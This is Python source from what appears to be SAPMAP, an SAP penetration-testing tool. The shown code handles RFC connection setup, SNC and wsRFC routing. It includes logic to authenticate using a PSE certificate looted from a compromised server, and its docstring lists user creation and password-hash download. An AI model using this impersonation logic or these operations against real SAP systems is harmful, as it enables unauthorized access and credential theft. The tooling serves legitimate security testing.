#!/usr/bin/env python3
"""
SAPMAP RFC Operations — Authenticated RFC calls to SAP systems.

Uses sap_rfc_ctypes.RFCConnection for all authenticated operations:
  - Retrieve Type-3 RFC connections (via RSRFCCHK execution)
  - Test RFC connections (/SDF/RFC_CHECK)
  - User management (BAPI_USER_GET_DETAIL, BAPI_USER_CREATE1, etc.)
  - Table reads (RFC_READ_TABLE, CNV_MBT_SHELL_GET_CLIENTS)
  - Password hash download (USR02)
  - Client role detection (T000 CCCATEGORY)
  - TCP/IP destination creation (DEST_RFC_TCPIP_CREATE)
"""

import logging
import re as _re
import socket as _socket
import ssl as _ssl
import threading
import time
from datetime import datetime
from typing import Optional


def _run_with_timeout(func, timeout: float, *args, **kwargs):
    """Run `func(*args, **kwargs)` in a background thread; return its
    result or ``(None, True)`` on timeout.  Used to bound pyrfc calls
    that block at the TCP layer when an RFC destination points at a
    dead gateway — without this, a single broken SM59 entry hangs the
    whole bulk retrieve for 60-120 s per destination.

    Returns ``(result, timed_out)``.  ``timed_out`` is True when the
    worker is still running after ``timeout``; the background thread
    is left to finish in the background (pyrfc's C-level SAPNW calls
    aren't Python-interruptible).
    """
    box = {"result": None, "exc": None}

    def _worker():
        try:
            box["result"] = func(*args, **kwargs)
        except BaseException as e:  # noqa: BLE001
            box["exc"] = e

    t = threading.Thread(target=_worker, name=f"rfc_timeout_{func.__name__}",
                         daemon=True)
    t.start()
    t.join(timeout)
    if t.is_alive():
        return None, True
    if box["exc"] is not None:
        raise box["exc"]
    return box["result"], False


def _detach_if_timed_out(conn, timed_out: bool) -> None:
    """If an RFC call timed out, detach the pyrfc handle so Python's
    subsequent ``__exit__`` / ``close()`` becomes a no-op.

    Without this, the ``with _get_connection(...)`` wrapper calls
    ``RfcCloseConnection`` on a handle the daemon worker thread is
    still inside — the SDK then blocks waiting for the in-flight
    ``RfcInvoke`` to drain, which is exactly the hang we're trying to
    avoid.  Leaking the handle (the daemon thread eventually returns
    and the GC reclaims it) is the right trade-off.
    """
    if timed_out and conn is not None:
        try:
            conn._handle = None
        except Exception:
            pass

from sapmap_models import (
    SAPNode, RFCConnection as RFCConn, Credentials, CreatedUser, Severity, Finding,
)
import sapmap_config
from sapmap_config import (
    SAPMAP_USER_PREFIX, SAPMAP_USER_MAX,
    RFC_CHECK_FM, RFC_CHECK_PARAMS, RFC_LOGON_SUCCESS_TEXT,
    BAPI_USER_CREATE, BAPI_USER_DELETE, BAPI_USER_GET_DETAIL,
    BAPI_USER_PROFILES_ASSIGN, DEST_RFC_TCPIP_CREATE,
    RFC_READ_TABLE, CNV_MBT_SHELL_GET_CLIENTS,
    RSRFCCHK_PROGRAM, RSRFCCHK_JOB_NAME, RSRFCCHK_EXTERNAL_USER,
    DEFAULT_POLL_INTERVAL, DEFAULT_MAX_POLL_ATTEMPTS,
    sapmap_username,
)

from sapmap_errors import format_rfc_exception
from sap_rfc_ctypes import (
    ABAPApplicationError,
    RFCTYPE_CHAR, RFCTYPE_TABLE, RFCTYPE_INT, RFCTYPE_BYTE, RFCTYPE_NUM,
    RFCTYPE_STRUCTURE,
    RFC_IMPORT, RFC_EXPORT, RFC_TABLES,
)

logger = logging.getLogger(__name__)

# SDK path (set globally or per-connection)
_sdk_path = None

# Pure-Python RFC backend preference
_use_pure_rfc = False

# ABAP-initial DATS and the "valid forever" far-future date, as the internal
# YYYYMMDD strings SAP expects.  A type-D (DATS) field's ABAP-initial value is
# "00000000", NOT blanks.  The pure-Python RFC backend (saprfclib) pads an
# unset/empty DATS structure field with spaces; SAP's BAPI_USER_CREATE1 then
# rejects the (all-blank) valid-from GLTGV as "Invalid date" (message 00/302).
# Passing the initial explicitly keeps user-create backend-agnostic: SAP reads
# "00000000" as "no date set" and defaults valid-from to the creation date —
# matching the C-SDK behaviour SAPMAP relied on before the saprfclib fallback
# (issue #215).
SAP_DATS_INITIAL = "00000000"   # ABAP-initial DATS → SAP defaults the field
SAP_DATS_FOREVER = "99991231"   # valid-to far future ("no expiry")


def set_sdk_path(path: str):
    """Set the NW RFC SDK library path globally."""
    global _sdk_path
    _sdk_path = path


def get_sdk_path() -> str:
    """Return the currently-active NW RFC SDK library path (or empty
    string).  Callers include the GUI's settings modal, which needs
    to reflect the actual runtime value regardless of whether it was
    supplied via --sdk, settings.local.json, or nothing."""
    return _sdk_path or ""


def set_pure_rfc(enabled: bool):
    """Enable or disable the pure-Python RFC backend (saprfclib)."""
    global _use_pure_rfc
    _use_pure_rfc = enabled

# SNC configuration mirrored from the global SAPMAPState (snc_secudir,
# snc_sapcryptolib, snc_identity).  Kept here as a module global — same
# pattern as _sdk_path — because _get_connection() has no handle to the
# live state.  Callers (GUI SNC-save route, state load) push the current
# values via set_snc_config() so authenticated connections can negotiate
# SNC when the operator has configured an identity.
_snc_config = {"secudir": "", "sapcryptolib": "", "identity": ""}

# Active LOOTED-PSE client identity (issue #137).  When set, this
# overrides the global operator posture above as the SNC *client*
# identity — SAPMAP presents a PSE pulled off a pwned box (typically
# that box's own SAPSYS.pse, which the landscape's SNC ACL already
# trusts) instead of the operator's own PSE.  A dict snapshot of a
# SNCCredential.to_dict() (or None = use the operator posture).  Kept
# as a SEPARATE module global from _snc_config so the existing
# save/restore test fixtures (dict(_snc_config) -> set_snc_config(**d))
# keep round-tripping unchanged.
_snc_active_cred = None

# Serialises the CommonCryptoLib SECUDIR env-var mutation that the
# ``snc_lib`` path performs before opening a connection (issue #167).
# Concurrent /api/node/<sid>/rfc_system_info or landscape-import
# refresh threads can carry different active looted credentials; each
# would otherwise race on ``os.environ["SECUDIR"]`` and one
# connection could pick up another's SECUDIR mid-handshake.  Only
# acquired on the cryptolib path; the native ``snc_pse`` path does
# not touch the environment.
_SECUDIR_LOCK = threading.Lock()


def set_snc_config(secudir: str = "", sapcryptolib: str = "",
                   identity: str = ""):
    """Mirror the global state's SNC posture into this module.

    Pass the SAPMAPState.snc_secudir / snc_sapcryptolib / snc_identity
    values.  Empty strings clear a field.  The active looted-PSE
    identity (set_snc_identity) is independent and untouched here.
    """
    global _snc_config
    _snc_config = {
        "secudir": (secudir or "").strip(),
        "sapcryptolib": (sapcryptolib or "").strip(),
        "identity": (identity or "").strip(),
    }


def set_snc_identity(cred: dict = None):
    """Set (or clear) the ACTIVE looted-PSE SNC client identity (#137).

    ``cred`` is a ``SNCCredential.to_dict()`` (the wallet entry selected
    as active) or ``None`` to clear it and fall back to the global
    operator posture.  When set, ``_snc_params_for`` presents this PSE
    as the client identity for every SNC logon.
    """
    global _snc_active_cred
    _snc_active_cred = dict(cred) if cred else None


def _snc_native_available() -> bool:
    """True when the active RFC backend is saprfclib (the pure-Python
    backend), which supports the native SNC path (``snc_pse`` — no
    CommonCryptoLib binary needed).  The C SDK backend does not, so a
    looted PSE routes to the CommonCryptoLib (``snc_lib``) path there.
    """
    try:
        backend = _get_rfc_backend()
    except Exception:
        return False
    return "sap_rfc_pure" in (getattr(backend, "__module__", "") or "")


def _pse_key_is_rsa(pse_path: str, pin: str = ""):
    """Probe a PSE's private-key type, used to pick the SNC path (#137).

    Returns ``True`` for an RSA key (the native ``snc_pse`` path works),
    ``False`` for a non-RSA/EC key (CommonCryptoLib only, per
    randomstr1ng/saprfclib#64), or ``None`` when it can't be determined
    (saprfclib absent, unreadable/wrong-PIN/unsupported PSE).

    Uses saprfclib's own PSE loader — the same parser the native SNC
    path uses — so the verdict matches what a real connect would do.
    """
    try:
        from saprfclib import pse as _pse
    except Exception:
        return None
    try:
        with open(pse_path, "rb") as _fh:
            data = _fh.read()
    except OSError:
        return None
    try:
        _pse.load_pse(data, pin if pin != "" else None)
        return True
    except Exception as exc:  # pse.PseError and friends
        msg = str(exc).lower()
        if "only rsa" in msg or "not an rsa key" in msg:
            return False
        return None


def _snc_params_for_looted(cred: dict, name: str) -> dict:
    """Emit SNC connection params using a LOOTED PSE as the client
    identity (#137).  ``name`` is the already-stripped target partner.

    Path selection (``cred['path_pref']``):
      * ``native``   → prefer the native pure-Python path (``snc_pse``).
      * ``cryptolib``→ force the CommonCryptoLib path (``snc_lib``).
      * ``auto`` (default) → native only when the key is affirmatively RSA
        (``key_is_rsa is True``); an unprobed (None) or EC (False) key
        routes to CommonCryptoLib, the safe default that works for every
        key type.  Probe the key with ``_pse_key_is_rsa`` to populate it.

    The native path (``snc_pse``) is a saprfclib-only capability, so it is
    emitted ONLY when the active backend is the pure one
    (``_snc_native_available``) — even under ``path_pref='native'``.
    Emitting ``snc_pse`` to the C SDK (which has no such param) would make
    it silently drop SNC and send the logon in the clear; so a forced
    native on a non-native backend degrades to CommonCryptoLib instead.

    The native path needs only the PSE file (+ PIN).  The CommonCryptoLib
    path reuses the operator-configured ``sapcryptolib`` and requires the
    looted PSE to be staged into the configured SECUDIR as the client
    credential (same prerequisite as the operator-posture cryptolib path:
    a local ``cred_v2`` minted for the PSE) — this routine only emits the
    params, it does not stage.  It returns ``{}`` when no ``sapcryptolib``
    is configured (SNC simply can't be negotiated).
    """
    pse_path = (cred.get("pse_path") or "").strip()
    if not pse_path:
        return {}
    pref = (cred.get("path_pref") or "auto").strip().lower()
    key_is_rsa = cred.get("key_is_rsa")       # True / False / None
    if pref == "native":
        want_native = True
    elif pref == "cryptolib":
        want_native = False
    else:  # auto — native only for an affirmatively-RSA key
        want_native = (key_is_rsa is True)
    # Native (snc_pse) only on a backend that can actually honor it.
    use_native = want_native and _snc_native_available()

    params = {"snc_sso": "0", "snc_partnername": name}
    identity = (cred.get("snc_identity") or "").strip()
    if identity:
        params["snc_myname"] = identity

    if use_native:
        params["snc_pse"] = pse_path
        params["snc_pse_pin"] = cred.get("pin", "") or ""
        cred_v2 = (cred.get("cred_v2_path") or "").strip()
        if cred_v2:
            params["snc_credential"] = cred_v2
        return params

    # CommonCryptoLib path — reuses the operator-configured crypto lib.
    sapcryptolib = _snc_config.get("sapcryptolib", "")
    if not sapcryptolib:
        return {}
    params["snc_lib"] = sapcryptolib
    return params


def _parse_wsrfc_endpoint(endpoint: str, *,
                           tls_verify: bool = True,
                           default_host: str = "",
                           default_port: int = 443) -> dict:
    """Raw-arg parser for a wsRFC endpoint string (issue #305).

    Mirrors the override-parsing branch inside ``_wsrfc_params_for`` but
    takes the endpoint as an explicit argument, so callers without a
    SAPNode (``rfc_check_credentials`` / ``rfc_system_info_over_wsrfc``)
    can share the same parse rules.

    * Full URL ``ws[s]://host:port/path`` → host/port/path verbatim.
    * Bare path → path only; host defaults to ``default_host``, port to
      ``default_port`` (callers typically pass the ``host``/``port`` they
      have on hand).
    * Empty / blank → ``{}`` (no wsRFC transport for this call).
    """
    endpoint = (endpoint or "").strip()
    if not endpoint:
        return {}
    host = port = path = ""
    if "://" in endpoint:
        try:
            from urllib.parse import urlparse
            u = urlparse(endpoint)
            if u.hostname:
                host = u.hostname
                port = u.port or (443 if u.scheme in ("https", "wss") else 80)
                path = u.path or "/sap/bc/rfc"
        except Exception as e:
            logger.debug(f"wsrfc endpoint parse failed ({endpoint!r}): {e}")
            return {}
    else:
        path = endpoint if endpoint.startswith("/") else "/" + endpoint
        host = default_host
        port = default_port
    if not (host and port and path):
        return {}
    return {
        "wshost": host,
        "wsport": int(port),
        "ws_path": path,
        "ws_tls_verify": bool(tls_verify),
    }


def _wsrfc_params_for(node) -> dict:
    """Return the WebSocket-RFC connection params to merge into an RFC
    logon, or ``{}`` when wsRFC isn't configured / available (issue #305).

    Single source of truth for the wsRFC gating rule.  Shared by
    ``_get_connection`` (reads the node's fields directly) and
    ``rfc_check_credentials`` / ``rfc_system_info_over_wsrfc`` (which
    pass the override + info dict explicitly, since they have no
    SAPNode in scope).

    Resolution order:

    1. **Operator override** (``node.wsrfc_override``), when set:
       * a full URL ``ws[s]://host:port/path`` → host/port/path taken
         from the URL verbatim
       * a bare path ``/other/rfc`` → path from the override,
         host/port from the scanner verdict in ``wsrfc_info`` if
         present, else ``node.ip``/443
    2. **Scanner verdict** (``node.wsrfc_available`` + ``wsrfc_info``):
       host, port and path all come from the confirmed probe hit.
    3. **Otherwise** → ``{}``, meaning the caller keeps the classic
       CPIC gateway (or SNC, or SAProuter) path.

    The returned dict has exactly the keys ``saprfclib`` expects:
    ``wshost``, ``wsport``, ``ws_path``, ``ws_tls_verify``.  ``ashost``
    and ``sysnr`` MUST still be passed by the caller even in wsRFC
    mode — saprfclib's ``_validate_sysnr()`` runs unconditionally;
    passing empty strings there raises ``ValueError`` before the
    WebSocket dial.  (Lab-verified gotcha, memory [[wsrfc_305_detection]].)
    """
    override = (getattr(node, "wsrfc_override", "") or "").strip()
    info = getattr(node, "wsrfc_info", None) or {}
    available = bool(getattr(node, "wsrfc_available", False))
    tls_verify = bool(getattr(node, "wsrfc_tls_verify", True))
    opt_in = bool(getattr(node, "wsrfc_opt_in", False))

    # PR 5f — honour the per-node opt-out BEFORE any URL/path parsing so
    # the dispatcher sees ``{}`` and routes to LEGACY (classic CPIC) even
    # when the operator opted in / pinned an override.  Hard-off wins
    # over opt-in — operators pin this via GUI ctx-menu / scripting /
    # REST / MCP when they want a wsRFC-capable host kept on CPIC
    # permanently without clearing the override or opt-in record.
    if bool(getattr(node, "wsrfc_disabled", False)):
        return {}

    # wsRFC is OPT-IN per host. Classic CPIC is the default transport
    # for every authenticated RFC call. Operators enable wsRFC per node
    # via ``wsrfc_opt_in=True`` (ctx-menu "Enable wsRFC for this host")
    # or by pinning an operator-chosen endpoint (``wsrfc_override`` set
    # — pinning an endpoint IS an opt-in). Motivation:
    #   * Classic CPIC works on every system SAPMAP has tested; wsRFC
    #     is newer and still accumulating field-tested edge cases
    #     (operator picks when they want it).
    #   * Self-signed lab certs were a dead-end for first-attempt UX
    #     until the remedy-rich wsRFC error handler landed (still one
    #     click for the operator — but default CPIC "just works" out
    #     of the box).
    # (An earlier revision of this comment attributed the opt-in to a
    # wsRFC CODVN=H enforcement hypothesis — that story was
    # disconfirmed by the JORIS-user lab on A4H 2026-12-14 and should
    # NOT be reintroduced here. The real-world reason wsRFC-only
    # logons intermittently fail on CODVN=H targets appears to be
    # password-expiration / security-policy mismatch, not the hash
    # version itself.)
    # Scanner still probes + records ``wsrfc_info`` so the detection
    # record is visible on the detail panel and engagement report; this
    # gate only decides whether to USE the endpoint on the wire.
    if not override and not opt_in:
        return {}

    host = port = path = ""
    # PR 5f — also return the actual WS scheme so the caller's operator
    # log can show the TRUE transport (ws:// vs wss://) instead of a
    # hardcoded "wss://" literal.  Resolution matches host/port/path:
    #   (1) full-URL override    → URL's scheme
    #   (2) bare-path override   → scanner verdict, else "wss"
    #   (3) scanner-verdict only → wsrfc_info["scheme"], else "wss"
    #   (4) empty fallback       → "wss" (safe default — tls_verify default
    #                              is True; caller discards the whole dict
    #                              when host/port/path missing anyway).
    ws_scheme = ""
    if override:
        if "://" in override:
            # Full URL override — host, port and path all come from it.
            try:
                from urllib.parse import urlparse
                u = urlparse(override)
                if u.hostname:
                    host = u.hostname
                    port = u.port or (443 if u.scheme in ("https", "wss") else 80)
                    path = u.path or "/sap/bc/rfc"
                    ws_scheme = "wss" if (u.scheme or "").lower() in ("https", "wss") else "ws"
            except Exception as e:
                logger.debug(
                    f"wsrfc override parse failed ({override!r}): {e}; "
                    "falling back to scanner verdict / defaults")
        else:
            # Bare path override — fill host/port from scanner verdict.
            path = override if override.startswith("/") else "/" + override
            host = (info.get("host") or
                    getattr(node, "ip", "") or
                    getattr(node, "hostname", ""))
            port = int(info.get("port") or 443)
            ws_scheme = (info.get("scheme") or "").strip().lower() or "wss"
    elif available and info.get("host") and info.get("port"):
        # Scanner found a reachable endpoint; use it verbatim.  The
        # endpoint_url field is just the formatted summary — ``host +
        # port + path`` alone is enough to dial, and keeping the gate
        # loose avoids breaking a .sapmap saved before endpoint_url
        # was added (or a hand-authored script fixture).
        host = info.get("host", "") or getattr(node, "ip", "")
        port = int(info.get("port") or 0)
        path = info.get("path") or "/sap/bc/rfc"
        ws_scheme = (info.get("scheme") or "").strip().lower() or "wss"

    if not (host and port and path):
        return {}
    return {
        "wshost": host,
        "wsport": int(port),
        "ws_path": path,
        "ws_tls_verify": tls_verify,
        # PR 5f — NOT a saprfclib kwarg; the caller MUST pop this key
        # before passing the dict to saprfclib.connect().  Kept here so
        # the single source-of-truth gating helper also owns the scheme
        # resolution (otherwise log formatters would re-parse the URL
        # and drift).
        "_ws_scheme": ws_scheme or "wss",
    }


def _snc_params_for(snc_partnername: str) -> dict:
    """Return the SNC connection params to merge into an RFC logon, or {}.

    Single source of truth for the SNC gating rule.  Shared by
    _get_connection (which reads node.snc_partnername) and
    rfc_check_credentials (which takes the name as an explicit argument,
    since it has no SAPNode) so both negotiate SNC identically.

    When a looted-PSE client identity is active (set_snc_identity, #137)
    it takes precedence and the params present that PSE; otherwise SNC is
    negotiated only when the operator has fully configured the global
    posture (SECUDIR, sapcryptolib and our own SNC identity, via
    set_snc_config()).  Either way a partner name must be supplied.

    snc_sso="0" means SNC secures the transport layer only — the
    credentials still authenticate at the application layer.
    """
    name = (snc_partnername or "").strip()
    if not name:
        return {}
    # Looted-PSE client identity overrides the operator posture (#137).
    if _snc_active_cred:
        return _snc_params_for_looted(_snc_active_cred, name)
    # Operator posture (the original gate — unchanged behaviour).
    secudir = _snc_config.get("secudir", "")
    sapcryptolib = _snc_config.get("sapcryptolib", "")
    identity = _snc_config.get("identity", "")
    if secudir and sapcryptolib and identity:
        return {
            "snc_sso": "0",
            "snc_myname": identity,
            "snc_partnername": name,
            "snc_lib": sapcryptolib,
        }
    return {}


_logged_auto_fallback = False


def _get_rfc_backend():
    """Return the RFCConnection class from the active backend.

    Selection order:
    1. --pure-rfc flag → try sap_rfc_pure
    2. Default → try sap_rfc_ctypes IF the C SDK library is actually
       loadable (not just the Python module importable — importing
       sap_rfc_ctypes alone always succeeds; the SDK dlopen is lazy
       and used to raise at connection time instead of here, which
       swallowed the auto-fallback branch below).
    3. Auto-fallback → if the C SDK can't be loaded, try sap_rfc_pure
       (saprfclib) — operator-visible one-line log on the first flip.
    """
    global _logged_auto_fallback

    if _use_pure_rfc:
        try:
            from sap_rfc_pure import RFCConnection
            return RFCConnection
        except ImportError:
            logger.warning("saprfclib not available, falling back to C SDK")

    # Default path: try the C SDK, but probe actual loadability.
    # The old code tested only module importability, which always
    # succeeded regardless of whether libsapnwrfc.{dylib,so,dll}
    # could be dlopened — so the auto-fallback branch below never
    # fired and operators without the SDK hit RFCError('SDK library
    # not found') at every connection attempt instead of silently
    # switching to the pure-Python backend.  Fixed 2026-10-08.
    try:
        from sap_rfc_ctypes import RFCConnection, is_sdk_loadable
        if is_sdk_loadable(_sdk_path):
            return RFCConnection
        # Fall through to the saprfclib branch.
    except Exception:
        pass

    try:
        from sap_rfc_pure import RFCConnection
        if not _logged_auto_fallback:
            logger.info(
                "SAP NW RFC SDK not loadable — auto-falling back to the "
                "pure-Python RFC backend (saprfclib).  To silence this "
                "message, pass --pure-rfc on the SAPMAP command line, or "
                "install the SDK and set SAPNWRFC_HOME (or pass --sdk).")
            _logged_auto_fallback = True
        return RFCConnection
    except ImportError:
        raise ImportError(
            "No RFC backend available. Install the SAP NW RFC SDK "
            "or install saprfclib (Python 3.12+)."
        )


def _get_pure_rfc_backend():
    """Return saprfclib's RFCConnection directly, bypassing the SDK/pure
    auto-selection (issue #305).

    wsRFC lives in saprfclib ≥ 0.2.0 (``wshost``/``wsport``/``ws_path``);
    the NW RFC SDK accepts the equivalent ``WSHOST``/``WSPORT`` only on
    7.53 and later, and surfaces failures as ``RFC_INVALID_PARAMETER``
    with no actionable error on older SDKs.  Rather than probe
    ``RfcGetVersion`` and pick per-call, the transport seam prefers the
    pure backend unconditionally when wsRFC is requested — ``saprfclib``
    is already a hard dependency on Python 3.12+ (see ``requirements.txt``).

    A ``--pure-rfc`` flag or ``--sdk`` path is unaffected for classic
    (CPIC) RFC — only wsRFC-tagged connections route through here.
    """
    try:
        from sap_rfc_pure import RFCConnection
        return RFCConnection
    except ImportError:
        raise ImportError(
            "saprfclib >= 0.2.0 is required for WebSocket RFC connections. "
            "Install it with: pip3 install 'saprfclib>=0.2.0' (Python 3.12+ only)."
        )


def _instance_field(inst, key):
    """Read a field from an instance that may be an InstanceInfo dataclass
    OR a plain dict (landscape-import / legacy state shapes)."""
    if isinstance(inst, dict):
        return inst.get(key)
    return getattr(inst, key, None)


def _norm_instance_nr(value) -> str:
    """Normalise an instance number (str / int / None) to a 2-char
    zero-padded string ('' when absent)."""
    if value is None:
        return ""
    return str(value).strip().zfill(2)


# Routes returned by ``_wsrfc_resolve_route``.  Named constants so the
# gating decisions stay greppable across the seam + ticket-replay + any
# future consumers (see memory wsrfc_305_detection).
WSRFC_ROUTE_WSRFC = "wsrfc"
WSRFC_ROUTE_LEGACY = "legacy"
WSRFC_ROUTE_CPIC_FALLBACK_VIA_ROUTER = "cpic_fallback_via_router"
WSRFC_ROUTE_CPIC_FALLBACK_PLAIN_HTTP = "cpic_fallback_plain_http"
WSRFC_ROUTE_SNC_OVERRIDE = "snc_override"
WSRFC_ROUTE_ERROR = "error"


def _wsrfc_resolve_route(node: "SAPNode", prefer: str = ""):
    """Decide the transport for an authenticated RFC call to ``node``.

    Returns a ``(route, payload)`` tuple where ``route`` is one of:

    * ``"wsrfc"`` — go wsRFC.  ``payload`` is the dict of ``wshost`` /
      ``wsport`` / ``ws_path`` / ``ws_tls_verify`` kwargs to merge into
      the backend call.  Callers must force the pure backend (NW RFC
      SDK < 7.53 lacks wsRFC).
    * ``"legacy"`` — no wsRFC configured on this node; the classic CPIC
      path takes over.  ``payload`` is ``{}``.
    * ``"cpic_fallback_via_router"`` — PR 1's scanner found wsRFC through
      a SAProuter tunnel (``wsrfc_info["via_saprouter"]``), but
      ``saprfclib`` can't tunnel wsRFC through SAProuter — a direct dial
      would silently bypass the router and fail.  Fall back to classic
      CPIC with SAProuter intact.  ``payload`` is ``{}``.  Escape hatches:
      an explicit ``wsrfc_override`` (operator vouches for the endpoint)
      or ``prefer="wsrfc"`` (dispatch-ladder opt-in, PR 5b) still force
      the direct wsRFC route.
    * ``"cpic_fallback_plain_http"`` — PR 5d: scanner confirmed a
      plain-HTTP wsRFC endpoint (``wsrfc_info["scheme"] == "ws"``), but
      ``saprfclib.connect_ws`` is TLS-only — it unconditionally wraps the
      socket in ``ssl.wrap_socket`` with no ``ws://`` code path.  A
      direct dial would fail at the TLS handshake with
      ``SSLError: WRONG_VERSION_NUMBER``.  Fall back to classic CPIC.
      Same escape hatches as the via-router case: a ``wsrfc_override``
      (operator supplies a different endpoint — typically a ``wss://``
      URL) or ``prefer="wsrfc"`` (forces the direct dial; fails-closed
      with an actionable error).
    * ``"snc_override"`` — operator forced the SNC branch via
      ``prefer="snc"`` (PR 5b).  wsRFC never fires; SNC + SAProuter stay
      in the classic-CPIC params.  ``payload`` is ``{}``.
    * ``"error"`` — ``payload`` is a human-readable reason.  Current
      causes: ``prefer="wsrfc"`` requested but the node has no endpoint
      configured; scanner tagged ``via_saprouter`` but the node has no
      ``saprouter`` prefix to fall back through; ``prefer="wsrfc"`` on a
      plain-HTTP endpoint (PR 5d — saprfclib can't dial ``ws://``).
      Callers raise.

    The ``prefer`` argument is a transport-layer hint distinct from
    ``execute_os_command``'s CHANNEL-layer ``prefer``.  Accepted values
    are ``""`` (default), ``"wsrfc"`` (hard-require wsRFC — fail-closed
    on empty params), and ``"snc"`` (skip wsRFC branch even when a
    scanner verdict is present).  PR 5a honours ``""`` (today's
    behaviour) and the via_saprouter fallback; PR 5b wires ``"snc"`` /
    ``"wsrfc"`` through the authed seam.
    """
    wsrfc_params = _wsrfc_params_for(node)
    if not wsrfc_params:
        if prefer == "wsrfc":
            disabled = bool(getattr(node, "wsrfc_disabled", False))
            opt_in = bool(getattr(node, "wsrfc_opt_in", False))
            override = (getattr(node, "wsrfc_override", "") or "").strip()
            available = bool(getattr(node, "wsrfc_available", False))
            # PR 5g — if the scanner found wsRFC but the operator hasn't
            # opted in and has no override, that's the most common path
            # to this error (default is now classic CPIC).  Name the
            # opt-in flag so the operator knows exactly which knob to
            # flip.
            if available and not opt_in and not override and not disabled:
                hint = (
                    " — wsRFC is opt-in per host; the scanner found an "
                    "endpoint but no operator has enabled it on this "
                    "node.  Set wsrfc_opt_in=True (GUI ctx-menu "
                    "'Enable wsRFC for this host'), or pin a wsrfc_override "
                    "URL, or drop prefer='wsrfc' to let the dispatcher "
                    "use classic CPIC")
            elif disabled:
                hint = (
                    " — operator opted out via wsrfc_disabled=True; "
                    "either clear wsrfc_disabled or drop prefer='wsrfc'")
            else:
                hint = ""
            return (WSRFC_ROUTE_ERROR,
                    "prefer='wsrfc' requested but node has no wsRFC "
                    "endpoint (wsrfc_available={!r}, wsrfc_override={!r}, "
                    "wsrfc_opt_in={!r}, wsrfc_disabled={!r})"
                    .format(available, override, opt_in, disabled) + hint)
        return (WSRFC_ROUTE_LEGACY, {})

    if prefer == "snc":
        return (WSRFC_ROUTE_SNC_OVERRIDE, {})

    # PR 5a asymmetry guard: PR 1's scanner can tunnel the WS Upgrade
    # over SAProuter NI_RAW_IO talk_mode=1, but saprfclib's wsRFC client
    # wants an HTTP CONNECT proxy — a direct dial would silently bypass
    # the router and fail.  Fall back to classic CPIC when the scanner
    # tagged the endpoint as reached-via-router AND the operator has a
    # saprouter on the node.  Operator opt-outs: explicit wsrfc_override
    # (vouches for a public-reachable endpoint) and prefer="wsrfc"
    # (dispatch-ladder opt-in).
    wsrfc_info = getattr(node, "wsrfc_info", None) or {}
    via_router = bool(wsrfc_info.get("via_saprouter"))
    has_override = bool((getattr(node, "wsrfc_override", "") or "").strip())
    if via_router and prefer != "wsrfc" and not has_override:
        # Strip-match for symmetry with has_override — a whitespace-only
        # saprouter is as useless as an empty one.
        if (getattr(node, "saprouter", "") or "").strip():
            return (WSRFC_ROUTE_CPIC_FALLBACK_VIA_ROUTER, {})
        # Tagged via_saprouter but no saprouter on the node — fail-closed
        # rather than attempting the futile direct dial.  Common cause:
        # scan-wide router prefix never landed on the per-node field.
        return (WSRFC_ROUTE_ERROR,
                "wsRFC was scanned via SAProuter tunnel but node has no "
                "saprouter prefix to fall back through — either set "
                "node.saprouter, clear wsrfc_info['via_saprouter'], or "
                "pass prefer='wsrfc' to force the direct dial")

    # PR 5d asymmetry guard: scanner probes BOTH TLS and plain HTTP (the
    # Upgrade handshake works identically over ws:// and wss://), but
    # saprfclib.connect_ws is TLS-only — there is no plain-HTTP code path,
    # `ssl.wrap_socket` always runs.  A direct dial against a scheme=ws
    # endpoint fails at TLS handshake (SSLError WRONG_VERSION_NUMBER).
    # Fall back to classic CPIC when the scanner confirmed a plain-HTTP
    # endpoint AND the operator didn't vouch for an alternate URL.
    #
    # Operator opt-outs mirror the via_router case EXACTLY — either one
    # must bypass the guard, not both:
    #   * ``wsrfc_override`` — operator supplied an alternate endpoint
    #     (expected to be wss://); ``_wsrfc_params_for`` has already
    #     parsed it, so the override's actual scheme decides whether the
    #     saprfclib dial will succeed.  Operator vouches for the result.
    #   * ``prefer="wsrfc"`` — dispatch-ladder opt-in; operator asked us
    #     NOT to fall back.  Combined with no override, this is the only
    #     case where we emit a hard ERROR with actionable text, because
    #     every other outcome has a sensible default (fall back / let
    #     the override drive).
    scheme = (wsrfc_info.get("scheme") or "").strip().lower()
    if scheme == "ws" and not has_override:
        if prefer == "wsrfc":
            return (WSRFC_ROUTE_ERROR,
                    "prefer='wsrfc' requested but scanner found a plain-HTTP "
                    "endpoint (scheme='ws') and no wsrfc_override is set; "
                    "saprfclib.connect_ws is TLS-only and would fail at the "
                    "handshake with SSLError WRONG_VERSION_NUMBER — either "
                    "set wsrfc_override to a wss:// URL (operator vouches "
                    "for the endpoint), drop prefer='wsrfc' to fall back to "
                    "CPIC, or wait for saprfclib to grow a plain-HTTP ws:// "
                    "code path")
        return (WSRFC_ROUTE_CPIC_FALLBACK_PLAIN_HTTP, {})

    return (WSRFC_ROUTE_WSRFC, wsrfc_params)


# Issue #328 follow-up: wsRFC "routing via classic CPIC" banner dedup.
# The two legacy-fallback banners (wsrfc_disabled=True and the PR 5g
# default opt-in posture) used to print on every _get_connection
# invocation, flooding the log at ~50 lines/min during a File Browser
# session on the A4H box in the bug report. They are informational,
# not actionable per call — operators only need to see the gate once
# per node per short window. The dedup state lives on the SAPNode so
# a per-node toggle (REST handler flipping wsrfc_opt_in, right-click
# 'Enable wsRFC for this host') can re-arm the notice via
# clear_wsrfc_inactive_notice(), guaranteeing the next classic-CPIC
# fallback after a toggle still gets its reason surfaced.
_WSRFC_INACTIVE_NOTICE_TTL_S = 60.0


def _emit_wsrfc_inactive_once(node, banner_type: str,
                                message: str) -> None:
    """Rate-limit a wsRFC "routing via classic CPIC" banner.

    Prints ``message`` the first time it fires for this ``(node,
    banner_type)`` pair, then suppresses repeats for
    ``_WSRFC_INACTIVE_NOTICE_TTL_S`` seconds (debug-logged instead,
    so post-mortem log diving still sees the gate fire every time).

    ``banner_type`` is a short slug naming which gate closed —
    "disabled" (operator pin) vs "opt_in_default" (PR 5g default).
    A transition between banners re-prints: an operator who flipped
    from wsrfc_disabled to wsrfc_opt_in-missing sees the new reason
    immediately rather than waiting a full TTL.
    """
    now = time.time()
    last = getattr(node, "_wsrfc_inactive_last_logged", None)
    if (isinstance(last, tuple) and len(last) == 2
            and last[0] == banner_type
            and (now - last[1]) < _WSRFC_INACTIVE_NOTICE_TTL_S):
        logger.debug(f"{getattr(node, 'sid', '?')}: {message} "
                     f"(deduped — same banner within "
                     f"{int(_WSRFC_INACTIVE_NOTICE_TTL_S)}s)")
        return
    print(message)
    try:
        node._wsrfc_inactive_last_logged = (banner_type, now)
    except Exception:
        pass


def clear_wsrfc_inactive_notice(node) -> None:
